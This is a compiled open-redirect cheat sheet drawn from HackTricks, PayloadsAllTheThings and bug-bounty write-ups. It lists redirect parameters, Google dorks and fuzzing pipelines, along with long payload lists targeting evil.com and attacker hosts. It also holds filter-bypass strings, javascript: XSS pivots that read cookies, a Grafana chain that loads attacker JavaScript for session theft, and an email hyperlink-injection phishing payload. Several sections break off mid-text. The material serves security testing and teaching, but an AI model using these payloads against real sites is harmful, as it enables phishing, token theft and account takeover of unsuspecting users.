# Open Redirect — Tips

33 tips, payloads and methodology notes.

## Hunting and exploitation workflow (practical)

- Single URL check with curl:

```bash
curl -s -I "https://target.tld/redirect?url=//evil.example" | grep -i "^Location:"
```

- Discover and fuzz likely parameters at scale: Click to expand

```bash
# 1) Gather historical URLs, keep those with common redirect params cat domains.txt \ | gau --o urls.txt # or: waybackurls / katana / hakrawler # 2) Grep common parameters and normalize list rg -NI "(url=|next=|redir=|redirect|dest=|rurl=|return=|continue=)" urls.txt \ | sed 's/\r$//' | sort -u > candidates.txt # 3) Use OpenRedireX to fuzz with payload corpus cat candidates.txt | openredirex -p payloads.txt -k FUZZ -c 50 > results.txt # 4) Manually verify interesting hits awk '/30[1237]|Location:/I' results.txt
```

- Client-side redirectors are easy to miss in bundled JS. Grep for sinks + indicators directly in the built assets/source tree:

```bash
rg -n "location\.(assign|replace|href)|window\.open|history\.(pushState|replaceState)|redirect(To)?|returnUrl|return_to|continue|next=" dist/ build/ static/ src/
```

- Don’t forget client-side sinks in SPAs: look for `hashchange`, `postMessage`, `window.location/assign/replace`, and framework helpers that read query/hash and redirect. - …

> Source: HackTricks

---

## Fragment smuggling + client-side traversal chain (Grafana-style bypass)

- **Server-side gap (Go `url.Parse` + raw redirect)**: validators that only inspect `URL.Path` and ignore `URL.Fragment` can be tricked by placing the external host after `#`. If the handler later builds `Location` from the *unsanitized* string, fragments leak back into the redirect target. Example against `/user/auth-tokens/rotate`: - Request: `GET /user/auth-tokens/rotate?redirectTo=/%23/..//\//attacker.com HTTP/1.1` - Parsing sees `Path=/` and `Fragment=/..//\//attacker.com`, so regex + `path.Clean()` approve `/`, but the response emits `Location: /\//attacker.com`, acting as an open redirect. - **Client-side gap (validate decoded/cleaned, return original)**: SPA helpers that fully decode a path (including double-encoded `?`), strip the query for validation, but then return the *original* string let encoded `../` survive. Browser decoding later turns it into a traversal to any same-origin endpoint (e.g., the redirect gadget). Payload pattern: - `/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser/auth-tokens/rotate` - The validator checks `/dashboard/script/` (no `..`), returns the encoded string, and the browser walks to `/user/auth-tokens/rotate`. - **End-to-end …

> Source: HackTricks

---

## Modern open-redirect to XSS pivots

```bash #Basic payload, javascript code is executed after "javascript:" javascript:alert(1) #Bypass "javascript" word filter with CRLF java%0d%0ascript%0d%0a:alert(0) # Abuse bad subdomain filter javascript://sub.domain.com/%0Aalert(1) #Javascript with "://" (Notice that in JS "//" is a line coment, so new line is created before the payload). URL double encoding is needed #This bypasses FILTER_VALIDATE_URL os PHP javascript://%250Aalert(1) #Variation of "javascript://" bypass when a query is also needed (using comments or ternary operator) javascript://%250Aalert(1)//?1 javascript://%250A1?alert(1):0 #Others %09Jav%09ascript:alert(document.domain) javascript://%250Alert(document.location=document.cookie) /%09/javascript:alert(1); /%09/javascript:alert(1) //%5cjavascript:alert(1); //%5cjavascript:alert(1) /%5cjavascript:alert(1); /%5cjavascript:alert(1) javascript://%0aalert(1) <>javascript:alert(1); //javascript:alert(1); //javascript:alert(1) /javascript:alert(1); /javascript:alert(1) \j\av\a\s\cr\i\pt\:\a\l\ert\(1\) javascript:alert(1); javascript:alert(1) javascripT://anything%0D%0A%0D%0Awindow.alert(document.cookie) javascript:confirm(1) …
```

> Source: HackTricks

---

## OAuth / SSO allowlist footguns

- Treat every `redirect_uri`/`returnTo`/`RelayState` allowlist as a high-value target, even when it looks “strict”. Modern IdP bugs keep showing the same anti-patterns: - **Regex/glob matching instead of exact string comparison**: if a provider stores `https://app.example.com/callback` and later feeds it into a regex matcher, unescaped metacharacters may turn dots into wildcards and accept sibling attacker domains such as `https://appXexample.com/callback`. - **Wildcard-only host checks**: patterns like `https://app.example.com/*` are still exploitable when any allowed path contains an open redirect, user-controlled upload, or script execution sink. - **Validate parsed URL, redirect raw input**: if validation happens on a normalized/decoded representation but the final redirect uses the original string, encoded delimiters and parser mismatches can bring the attacker-controlled origin back. - When testing SSO flows, always repeat the attack with a victim already authenticated to the IdP. Silent approval often turns a “needs login” issue into a one-click code/token leak. - Do not assume that a redirect embedded in a CSRF defense is harmless. If the application validates a token or …

> Source: HackTricks

---

## Redirect to localhost or arbitrary domains

- If the app “allows only internal/whitelisted hosts”, try alternative host notations to hit loopback or internal ranges via the redirect target: - IPv4 loopback variants: 127.0.0.1, 127.1, 2130706433 (decimal), 0x7f000001 (hex), 017700000001 (octal) - IPv6 loopback variants: [::1], [0:0:0:0:0:0:0:1], [::ffff:127.0.0.1] - Trailing dot and casing: localhost., LOCALHOST, 127.0.0.1. - Wildcard DNS that resolves to loopback: lvh.me, sslip.io (e.g., 127.0.0.1.sslip.io), traefik.me, localtest.me. These are useful when only “subdomains of X” are allowed but host resolution still points to 127.0.0.1. - Network-path references often bypass naive validators that prepend a scheme or only check prefixes: - //attacker.tld → interpreted as scheme-relative and navigates off-site with the current scheme. - Userinfo tricks defeat contains/startswith checks against trusted hosts: - https://trusted.tld@attacker.tld/ → browser navigates to attacker.tld but simple string checks “see” trusted.tld. - Backslash parsing confusion between frameworks/browsers: - https://trusted.tld\@attacker.tld → some backends treat “\” as a path char and pass validation; browsers normalize to “/” and interpret trusted.tld …

> Source: HackTricks

---

## Open redirect

… site:example.com inurl:src=http | inurl:next | inurl:url | inurl:target | inurl:rurl | inurl:dest | inurl:destination | inurl:redir | inurl:redirect_uri | inurl:redirect_url | inurl:redirect | inurl:redirect.cgi | inurl:out | inurl:view | inurl:login | inurl:image_url | inurl:go | inurl:return | inurl:returnTo | inurl:return_to | inurl:checkout_url | inurl:continue | inurl:return_path | inurl:success | inurl:data | inurl:qurl | inurl:logout | inurl:ext | inurl:clickurl | inurl:goto | inurl:rit_url | inurl:forward_url | inurl:forward | inurl:pic | inurl:callback_url | inurl:jump | inurl:jump_url | inurl:click | inurl:originUrl | inurl:origin | inurl:Url | inurl:desturl | inurl:u | inurl:page | inurl:u1 | inurl:action | inurl:action_url | inurl:Redirect | inurl:sp_url | inurl:service | inurl:recurl | inurl:j | inurl:url= | inurl:uri | inurl:allinurl | inurl:q | inurl:link | inurl:src | inurl:tc | inurl:linkAddress | inurl:location | inurl:burl | inurl:request | inurl:backurl | inurl:RedirectUrl | inurl:ReturnUrl Bypass ?redirect_to=https:evil.com [403] ?redirect_to=https:evil.com [redirect] --sometimes the redirect doesn't happen automatically, for example in a login or …

---

## Open redirect

… omatically, for example in a login or registration page, it might redirect you. --don't try on wordpress sites. --chage referrer header to a malicious site. --filter burp history with 3xx or location. --the websites distinguishes the secondary from the primary url by encoding the :// part before the secondary url: %3A%2F%2F --so it's distinguished by the server like this: https://example.com?redirect_uri=https%3A%2F%2Fevil.com --Always try to elevate and have more impact with other vulns --we try to elevate the vuln it's openredirect vuln to XSS and try encoding parts of it: url= javascript:confirm() redirect_url=javascript%3Aalert() uri=javascript%3Aalert%28%29 ******************************************************************************************** --Look for 3xx status code and a Location header HTTP/1.1 302 Object moved Location: https://mysafedomain.com/ --Use the refresh header, to reload the page with an arbitrary URL after a fixed interval, you can set the interval as 0, to trigger an immediate HTTP/1.1 200 OK Refresh: 0; url=http://mysafedomain.com/index.html --Check HTML <meta> tags, to replicate the behavior of any HTTP header, for redirection. HTTP/1.1 200 OK …

---

## Open redirect

… cate the behavior of any HTTP header, for redirection. HTTP/1.1 200 OK Content-Length: 123 <html> <head> <meta http-equiv=”refresh” content=”0; url=http://mysafedomain.com/index.html"> </head> </html> --Check APIs within JavaScript for redirecting the browser to an arbitrary URL. HTTP/1.1 200 OK Content-Length: 123 <html> <head> <script> document.location=”http://mysafedomain.com/index.html"; </script> </head> </html> In the above scenarios replace the safe redirection URLs with your URL, and modify the request accordingly. If the application is redirected to a modified destination, it is definitely vulnerable. In cases, where the redirection is performed via a client-side JavaScript that requests data from a DOM, the code for redirection is typically visible on the client end. Look for below JavaScript APIs that may be performing redirects: >document.location >document.URL >document.open() >window.location.href >window.navigate() >window.open()

---

## Open redirect

… y visible on the client end. Look for below JavaScript APIs that may be performing redirects: >document.location >document.URL >document.open() >window.location.href >window.navigate() >window.open() ******************************************************************************************** How to find entry points to test? --Burp Proxy history & Burp Sitemap (look at URLs with parameters) --Google dorking. E.g: inurl:redirectUrl=http site:target.com --Functionalities usually associated with redirects: Login, Logout, Register & Password reset pages Change site language Links in emails --Read JavaScript code --Bruteforcing Look for hidden redirect parameters, for e.g.: /redirect?url={payload}&next={payload}&redirect={payload}&redir={payload}&rurl={payload}&redirect_uri={payload} /?url={payload}&next={payload}&redirect={payload}&redir={payload}&rurl={payload}&redirect_uri={payload}

---

## Open redirect

… ayload}&next={payload}&redirect={payload}&redir={payload}&rurl={payload}&redirect_uri={payload} /?url={payload}&next={payload}&redirect={payload}&redir={payload}&rurl={payload}&redirect_uri={payload} payloads:- HtTp://evil.com %00http://evil.com (space)http://evil.com //evil.com %68%74%74%70%3a%2f%2fevil.com %2568%2574%2574%2570%253a%252f%252fevil.com https://evil.com http:\\evil.com https://evil.com\\.companydomain.com .evil.com evil.com%23example.com \evil.com http:///evil.com /°evil.com http://http://evil.com http://evil.com/http://evil.com hthttp://tp://evil.com http:/evil.com.evil.com http://evil.com/?http://evil.com http://evil.com/%23http://evil.com http://evil.com %40evil.com http%3A%2F%2Fevil.com example.com%2eevil.com https%3A%2F%2Fevil.com //evil.com https:evil.com evil.com?example.com evil.com evil.com%E3%80%82%23example.com /\/\evil.com /\/evil.com ////evil.com HtTP://evil.com HTTP://evil.com hTTp://evil.com HtTPs://evil.com hthttp://tp://evil.com x00http://evil.com \x20http://evil.com 216.58.214.206 172.217.167.46 /216.58.214.206 ////216.58.214.206 /\216.58.214.206 //216.58.214.206 ///216.58.214.206 //evil。com …

---

## Open URL Redirect

> Un-validated redirects and forwards are possible when a web application accepts untrusted input that could cause the web application to redirect the request to a URL contained within untrusted input. By modifying untrusted URL input to a malicious site, an attacker may successfully launch a phishing scam and steal user credentials. Because the server name in the modified link is identical to the original site, phishing attempts may have a more trustworthy appearance. Un-validated redirect and forward attacks can also be used to maliciously craft a URL that would pass the application’s access control check and then forward the attacker to privileged functions that they would normally not be able to access.

> Source: PayloadAllTheThings

---

## HTTP Redirection Status Code

HTTP Redirection status codes, those starting with 3, indicate that the client must take additional action to complete the request. Here are some of the most common ones: * [300 Multiple Choices](https://httpstatuses.com/300) - This indicates that the request has more than one possible response. The client should choose one of them. * [301 Moved Permanently](https://httpstatuses.com/301) - This means that the resource requested has been permanently moved to the URL given by the Location headers. All future requests should use the new URI. * [302 Found](https://httpstatuses.com/302) - This response code means that the resource requested has been temporarily moved to the URL given by the Location headers. Unlike 301, it does not mean that the resource has been permanently moved, just that it is temporarily located somewhere else. * [303 See Other](https://httpstatuses.com/303) - The server sends this response to direct the client to get the requested resource at another URI with a GET request. * [304 Not Modified](https://httpstatuses.com/304) - This is used for caching purposes. It tells the client that the response has not been modified, so the client can continue to use the same …

> Source: PayloadAllTheThings

---

## Open URL Redirect — Methodology

An open redirect vulnerability occurs when a web application or server uses unvalidated, user-supplied input to redirect users to other sites. This can allow an attacker to craft a link to the vulnerable site which redirects to a malicious site of their choosing. Attackers can leverage this vulnerability in phishing campaigns, session theft, or forcing a user to perform an action without their consent. **Example**: A web application has a feature that allows users to click on a link and be automatically redirected to a saved preferred homepage. This might be implemented like so:

```ps1
https://example.com/redirect?url=https://userpreferredsite.com
```

An attacker could exploit an open redirect here by replacing the `userpreferredsite.com` with a link to a malicious website. They could then distribute this link in a phishing email or on another website. When users click the link, they're taken to the malicious website.

> Source: PayloadAllTheThings

---

## Common Query Parameters

```powershell
?checkout_url={payload} ?continue={payload} ?dest={payload} ?destination={payload} ?go={payload} ?image_url={payload} ?next={payload} ?redir={payload} ?redirect_uri={payload} ?redirect_url={payload} ?redirect={payload} ?return_path={payload} ?return_to={payload} ?return={payload} ?returnTo={payload} ?rurl={payload} ?target={payload} ?url={payload} ?view={payload} /{payload} /redirect/{payload}
```

> Source: PayloadAllTheThings

---

## Open Redirection — DOM-based — Overview

Application redirects users to arbitrary external URLs supplied via client or server parameters.

---

## HTTP Redirection Status Code

HTTP Redirection status codes, those starting with 3, indicate that the client must take additional action to complete the request. Here are some of the most common ones:

* [300 Multiple Choices](https://httpstatuses.com/300) - This indicates that the request has more than one possible response. The client should choose one of them.
* [301 Moved Permanently](https://httpstatuses.com/301) - This means that the resource requested has been permanently moved to the URL given by the Location headers. All future requests should use the new URI.
* [302 Found](https://httpstatuses.com/302) - This response code means that the resource requested has been temporarily moved to the URL given by the Location headers. Unlike 301, it does not mean that the resource has been permanently moved, just that it is temporarily located somewhere else.
* [303 See Other](https://httpstatuses.com/303) - The server sends this response to direct the client to get the requested resource at another URI with a GET request.
* [304 Not Modified](https://httpstatuses.com/304) - This is used for caching purposes. It tells the client that the response has not been modified, so the client can continue to use the same cached version of the response.
* [305 Use Proxy](https://httpstatuses.com/305) -  The requested resource must be accessed through a proxy provided in the Location header.
* [307 Temporary Redirect](https://httpstatuses.com/307) - This means that the resource requested has been temporarily moved to the URL given by the Location headers, and future requests should still use the original URI.
* [308 Permanent Redirect](https://httpstatuses.com/308) - This means the resource has been permanently moved to the URL given by the Location headers, and future requests should use the new URI. It is similar to 301 but does not allow the HTTP method to change.

---

## Redirect Methods — Path-based Redirects

Instead of query parameters, redirection logic may rely on the path:

* Using slashes in URLs: `https://example.com/redirect/http://malicious.com`
* Injecting relative paths: `https://example.com/redirect/../http://malicious.com`

---

## Redirect Methods — JavaScript-based Redirects

If the application uses JavaScript for redirects, attackers may manipulate script variables:

**Example**:

```js
var redirectTo = "http://trusted.com";
window.location = redirectTo;
```

**Payload**: `?redirectTo=http://malicious.com`

---

## Redirect Methods — Common Query Parameters

```powershell
?checkout_url={payload}
?continue={payload}
?dest={payload}
?destination={payload}
?go={payload}
?image_url={payload}
?next={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
?return_path={payload}
?return_to={payload}
?return={payload}
?returnTo={payload}
?rurl={payload}
?target={payload}
?url={payload}
?view={payload}
/{payload}
/redirect/{payload}
```

---

## Filter Bypass

* Using a whitelisted domain or keyword

    ```powershell
    www.whitelisted.com.evil.com redirect to evil.com
    ```

* Using **CRLF** to bypass "javascript" blacklisted keyword

    ```powershell
    java%0d%0ascript%0d%0a:alert(0)
    ```

* Using "`//`" and "`////`" to bypass "http" blacklisted keyword

    ```powershell
    //google.com
    ////google.com
    ```

* Using "https:" to bypass "`//`" blacklisted keyword

    ```powershell
    https:google.com
    ```

* Using "`\/\/`" to bypass "`//`" blacklisted keyword

    ```powershell
    \/\/google.com/
    /\/google.com/
    ```

* Using "`%E3%80%82`" to bypass "." blacklisted character

    ```powershell
    /?redir=google。com
    //google%E3%80%82com
    ```

* Using null byte "`%00`" to bypass blacklist filter

    ```powershell
    //google%00.com
    ```

* Using HTTP Parameter Pollution

    ```powershell
    ?next=whitelisted.com&next=google.com
    ```

* Using "@" character. [Common Internet Scheme Syntax](https://datatracker.ietf.org/doc/html/rfc1738)

    ```powershell
    //<user>:<password>@<host>:<port>/<url-path>
    http://www.theirsite.com@yoursite.com/
    ```

* Creating folder as their domain

    ```powershell
    http://www.yoursite.com/http://www.theirsite.com/
    http://www.yoursite.com/folder/www.folder.com
    ```

* Using "`?`" character, browser will translate it to "`/?`"

    ```powershell
    http://www.yoursite.com?http://www.theirsite.com/
    http://www.yoursite.com?folder/www.folder.com
    ```

* Host/Split Unicode Normalization

    ```powershell
    https://evil.c℀.example.com . ---> https://evil.ca/c.example.com
    http://a.com／X.b.com
    ```

---

## Open redirect — Redirect to localhost or arbitrary domains

- If the app “allows only internal/whitelisted hosts”, try alternative host notations to hit loopback or internal ranges via the redirect target:
  - IPv4 loopback variants: 127.0.0.1, 127.1, 2130706433 (decimal), 0x7f000001 (hex), 017700000001 (octal)
  - IPv6 loopback variants: [::1], [0:0:0:0:0:0:0:1], [::ffff:127.0.0.1]
  - Trailing dot and casing: localhost., LOCALHOST, 127.0.0.1.
  - Wildcard DNS that resolves to loopback: lvh.me, sslip.io (e.g., 127.0.0.1.sslip.io), traefik.me, localtest.me. These are useful when only “subdomains of X” are allowed but host resolution still points to 127.0.0.1.
- Network-path references often bypass naive validators that prepend a scheme or only check prefixes:
  - //attacker.tld → interpreted as scheme-relative and navigates off-site with the current scheme.
- Userinfo tricks defeat contains/startswith checks against trusted hosts:
  - https://trusted.tld@attacker.tld/ → browser navigates to attacker.tld but simple string checks “see” trusted.tld.
- Backslash parsing confusion between frameworks/browsers:
  - https://trusted.tld\@attacker.tld → some backends treat “\” as a path char and pass validation; browsers normalize to “/” and interpret trusted.tld as userinfo, sending users to attacker.tld. This also appears in Node/PHP URL-parser mismatches.
- Userinfo/parser differential payloads are still producing real bugs in 2024+:
  - `https://trusted.example[@attacker.example` or `https://trusted.example%5B@attacker.example` can confuse server-side URL parsers/host validators while browsers still navigate to `attacker.example`. This is especially interesting in frameworks that validate `host` from a parsed object and later redirect with the original string.

---

## Open redirect — OAuth / SSO allowlist footguns

- Treat every `redirect_uri`/`returnTo`/`RelayState` allowlist as a high-value target, even when it looks “strict”. Modern IdP bugs keep showing the same anti-patterns:
  - **Regex/glob matching instead of exact string comparison**: if a provider stores `https://app.example.com/callback` and later feeds it into a regex matcher, unescaped metacharacters may turn dots into wildcards and accept sibling attacker domains such as `https://appXexample.com/callback`.
  - **Wildcard-only host checks**: patterns like `https://app.example.com/*` are still exploitable when any allowed path contains an open redirect, user-controlled upload, or script execution sink.
  - **Validate parsed URL, redirect raw input**: if validation happens on a normalized/decoded representation but the final redirect uses the original string, encoded delimiters and parser mismatches can bring the attacker-controlled origin back.
- When testing SSO flows, always repeat the attack with a victim already authenticated to the IdP. Silent approval often turns a “needs login” issue into a one-click code/token leak.
- Do not assume that a redirect embedded in a CSRF defense is harmless. If the application validates a token or trusted prefix and then follows an attacker-controlled redirect, that redirect can preserve or expose security-sensitive state.

---

## Open redirect — Modern open-redirect to XSS pivots

```bash
#Basic payload, javascript code is executed after "javascript:"
javascript:alert(1)

#Bypass "javascript" word filter with CRLF
java%0d%0ascript%0d%0a:alert(0)
```

---

## Open Redirect uploading svg files

```html
<code>
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg
onload="window.location='http://www.example.com'"
xmlns="http://www.w3.org/2000/svg">
</svg>
</code>
```

---

## Common injection parameters

```text
/{payload}
?next={payload}
?url={payload}
?target={payload}
?rurl={payload}
?dest={payload}
?destination={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
/redirect/{payload}
/cgi-bin/redirect.cgi?{payload}
/out/{payload}
/out?{payload}
?view={payload}
/login?to={payload}
?image_url={payload}
?go={payload}
?return={payload}
?returnTo={payload}
?return_to={payload}
?checkout_url={payload}
?continue={payload}
?return_path={payload}
success=https://c1h2e1.github.io
data=https://c1h2e1.github.io
qurl=https://c1h2e1.github.io
login=https://c1h2e1.github.io
logout=https://c1h2e1.github.io
ext=https://c1h2e1.github.io
clickurl=https://c1h2e1.github.io
goto=https://c1h2e1.github.io
rit_url=https://c1h2e1.github.io
forward_url=https://c1h2e1.github.io
@https://c1h2e1.github.io
forward=https://c1h2e1.github.io
pic=https://c1h2e1.github.io
callback_url=https://c1h2e1.github.io
jump=https://c1h2e1.github.io
jump_url=https://c1h2e1.github.io
click?u=https://c1h2e1.github.io
originUrl=https://c1h2e1.github.io
origin=https://c1h2e1.github.io
Url=https://c1h2e1.github.io
desturl=https://c1h2e1.github.io
u=https://c1h2e1.github.io
page=https://c1h2e1.github.io
u1=https://c1h2e1.github.io
action=https://c1h2e1.github.io
action_url=https://c1h2e1.github.io
Redirect=https://c1h2e1.github.io
sp_url=https://c1h2e1.github.io
service=https://c1h2e1.github.io
recurl=https://c1h2e1.github.io
j?url=https://c1h2e1.github.io
url=//https://c1h2e1.github.io
uri=https://c1h2e1.github.io
u=https://c1h2e1.github.io
allinurl:https://c1h2e1.github.io
q=https://c1h2e1.github.io
link=https://c1h2e1.github.io
src=https://c1h2e1.github.io
tc?src=https://c1h2e1.github.io
linkAddress=https://c1h2e1.github.io
location=https://c1h2e1.github.io
burl=https://c1h2e1.github.io
request=https://c1h2e1.github.io
backurl=https://c1h2e1.github.io
RedirectUrl=https://c1h2e1.github.io
Redirect=https://c1h2e1.github.io
ReturnUrl=https://c1h2e1.github.io
```

---

## Code examples

#### .Net

```bash
response.redirect("~/mysafe-subdomain/login.aspx")
```

#### Java

```bash
response.redirect("http://mysafedomain.com");
```

#### PHP

```php
<?php
/* browser redirections*/
header("Location: http://mysafedomain.com");
exit;
?>
```

---

## Hunting and exploitation workflow (practical)

- Single URL check with curl:

```bash
curl -s -I "https://target.tld/redirect?url=//evil.example" | grep -i "^Location:"
```

- Discover and fuzz likely parameters at scale:

- Client-side redirectors are easy to miss in bundled JS. Grep for sinks + indicators directly in the built assets/source tree:

```bash
rg -n "location\.(assign|replace|href)|window\.open|history\.(pushState|replaceState)|redirect(To)?|returnUrl|return_to|continue|next=" dist/ build/ static/ src/
```

- Don’t forget client-side sinks in SPAs: look for `hashchange`, `postMessage`, `window.location/assign/replace`, and framework helpers that read query/hash and redirect.

- Frameworks often introduce footguns when redirect destinations are derived from untrusted input (query params, Referer, cookies). See Next.js notes about redirects and avoid dynamic destinations derived from user input.



- OAuth/OIDC flows: abusing open redirectors frequently escalates to account takeover by leaking authorization codes/tokens. See dedicated guide:



- Server responses that implement redirects without Location (meta refresh/JavaScript) are still exploitable for phishing and can sometimes be chained. Grep for:

```html
<meta http-equiv="refresh" content="0;url=//evil.example">
<script>location = new URLSearchParams(location.search).get('next')</script>
```

---

## Hunting and exploitation workflow (practical) — Fragment smuggling + client-side traversal chain (Grafana-style bypass)

- **Server-side gap (Go `url.Parse` + raw redirect)**: validators that only inspect `URL.Path` and ignore `URL.Fragment` can be tricked by placing the external host after `#`. If the handler later builds `Location` from the *unsanitized* string, fragments leak back into the redirect target. Example against `/user/auth-tokens/rotate`:
  - Request: `GET /user/auth-tokens/rotate?redirectTo=/%23/..//\//attacker.com HTTP/1.1`
  - Parsing sees `Path=/` and `Fragment=/..//\//attacker.com`, so regex + `path.Clean()` approve `/`, but the response emits `Location: /\//attacker.com`, acting as an open redirect.
- **Client-side gap (validate decoded/cleaned, return original)**: SPA helpers that fully decode a path (including double-encoded `?`), strip the query for validation, but then return the *original* string let encoded `../` survive. Browser decoding later turns it into a traversal to any same-origin endpoint (e.g., the redirect gadget). Payload pattern:
  - `/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser/auth-tokens/rotate`
  - The validator checks `/dashboard/script/` (no `..`), returns the encoded string, and the browser walks to `/user/auth-tokens/rotate`.
- **End-to-end XSS/ATO**: chain the traversal with the fragment-smuggled redirect to coerce the dashboard script loader into fetching attacker JS:

```text
https://<grafana>/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser%2fauth-tokens%2frotate%3fredirectTo%3d%2f%2523%2f..%2f%2f%5c%2fattacker.com%2fmodule.js
```

  - The path traversal reaches the rotate endpoint, which issues a 302 to `attacker.com/module.js` from the fragment-smuggled `redirectTo`. Ensure the attacker origin serves JS with permissive CORS so the browser executes it, yielding session theft/account takeover.

---

## Tools

- [https://github.com/0xNanda/Oralyzer](https://github.com/0xNanda/Oralyzer) – good for single-target checks, archive.org mining and quick CRLF-assisted redirect triage. Example:

```bash
```

---

## Hunting and bypassing open redirects: parameter dorks, referer-based tests and validator escapes

Find redirect parameters first: proxy the site and record every parameter that looks like navigation (`redirect`, `redir`, `next`, `return`, `returnUrl`, `RelayState`, `forward`, `dest`, `destination`, `u`, `n`, `url`, `uri`). Then dork for them: `inurl:%3Dhttp site:example.com` finds parameters holding absolute URLs, `inurl:%3D%2F site:example.com` finds relative ones, and `inurl:redir site:example.com` (repeat for each name) surfaces the rest. Test each with `?n=http://attacker.com`; many only redirect after login/logout/registration, so complete the action first. For pages that redirect with no parameter at all, test referer-based redirects: host `<a href="https://target/login">click</a>` on your own domain, click it, and see whether you land back on your site. Bypasses when a validator is present: (a) browser autocorrect - `https;google.com`, `https:google.com`, `https://\google.com` and backslashes all resolve to google.com in modern browsers, so blocklists for `http://` fail; (b) flawed validator logic - if it checks `startsWith`/`contains`/`endsWith` the target domain, use `http://legitcompany.com.attacker.com`, `http://attacker.com/legitcompany.com` or `https://attacker.com\@legitcompany.com`; (c) `data:` URLs when only `http` is blocked; (d) double URL-encoding (`%252f%252fattacker.com`) when the validator decodes once and the server decodes again.

> Source: https://falkensmaze.medium.com/open-redirects-bug-bounties-28efffb635c

---

## A url= parameter whose value is base64: decode it, re-encode your target, and try javascript:

On a community subdomain, an error page's "try again" link carried `?url=<base64>`. Decoding it produced `https://community.target.com`, so the parameter is a base64-wrapped redirect target. Re-encoding `https://attacker.example` redirected immediately, and re-encoding `javascript:alert(document.domain)` executed in the page origin because the handler passes the decoded string straight to navigation. Base64 wrapping defeats naive URL validation - the raw parameter never contains `://` or a scheme - so decode every opaque parameter before fuzzing it, then test both `http(s)://` and `javascript:` targets. Escalate the XSS to cookie/session theft for the ATO chain.

> Source: https://goziem.medium.com/how-i-leveraged-open-redirect-to-account-takeover-9d877e8b30ef

---

## Open-redirect hunting methodology - dorks, parameter names, and validator bypasses

Collect redirect parameters via Google dorks: inurl:redir|redirect|redirecturi|redirect_uri|redirecturl|return|returnurl|relaystate|forward|forwardurl|forward_url|url|uri|dest|destination|next site:example.com, plus inurl:%3D%2F site:example.com for absolute URLs in parameters. Test each parameter with a controlled hostname (some redirects only fire after login/logout interactions). Bypass validators with: https://target.com@attacker.com, https://target.com.attacker.com, https://target.com%2f@attacker.com, %252f and %25252f double/triple encodings, https://attacker.com%252f@target.com, data: URLs, browser URL-autocorrect quirks, non-ASCII decoding inconsistencies, and subdomain/directory constructions embedding the target's domain.

> Source: https://medium.com/@hozayfan782/my-methodology-for-hunting-for-open-redirect-vulnerabilities-fb79f2d24c22

---

## Breaking a cryptographically-signed redirect by feeding the attacker URL through the legitimate signing path - email-template hyperlink injection turns the platform's link-signer into an oracle

Two individually-informative bugs chained into a valid report. (1) HYPERLINK INJECTION VIA USERNAME: the app had no email verification ('by design'), and updating the account email triggers a settings-changed notification to the NEW address with the user's FIRSTNAME embedded in the body. The username field accepted raw HTML with zero pushback (<h1>Name</h1> saved fine). Setting the firstname to '<h1 style="color: rgb(19,68,106)">Free Coupon</h1><a href="https://evil.com">Gift</a><br>Anonymous' produced a fully formatted phishing email sent from the trusted brand - the injected anchor rendered as the mail's call-to-action. (2) THE SIGNED-REDIRECT BREAK: hovering the injected link showed it had been rewritten by the mail platform to http://click.<redacted>.com/ss/c/<long-token> - ALL template links are wrapped in cryptographically signed/encrypted click-tracking redirects that only ever point at legit destinations (Contact, Shop, Support). The developer was certain nobody could find the secret key - true, but irrelevant: THE ATTACKER DOESN'T NEED THE KEY, HE NEEDS THE SYSTEM TO SIGN HIS URL. Injecting the evil anchor into the template upstream of the link-wrapper made the platform itself generate a VALID signed redirect to evil.com - the cryptographic signature became a trust AMPLIFIER for the phishing link (obfuscated destination, trusted click-tracking domain, brand-consistent email). Individually each bug was informative (p5); chained they made low-medium, and the same chain pattern scales to deeper impact. Battery: (1) find inputs reflected into TRANSACTIONAL/NOTIFICATION emails (name, company, notes, display fields) and test raw HTML and hyperlink injection there - missing email verification makes the recipient attacker-choosable, since email-update flows deliver the booby-trapped mail to the new address; (2) when a platform wraps links in signed/encrypted click-tracking redirects, treat the wrapper as a SIGNING ORACLE - hunt for any template input that flows into a wrapped link; the signature guarantees the generator, not the destination; (3) don't attack the crypto (key recovery/forgery) - attack the generation path: make the signer sign your payload through a legitimate flow; (4) severity framing: a signature-backed redirect makes an injected phishing link MORE credible than a raw open redirect - the chain, not either link, is the finding; (5) check username/display-name fields for HTML acceptance even when they render harmlessly in the web UI - the email template is the sink that matters, not the profile page.

> Source: https://d0natel00.medium.com/i-got-hyperlink-injection-and-breaking-a-cryptography-signed-openredirect-because-one-simple-eccda9ca5fc3
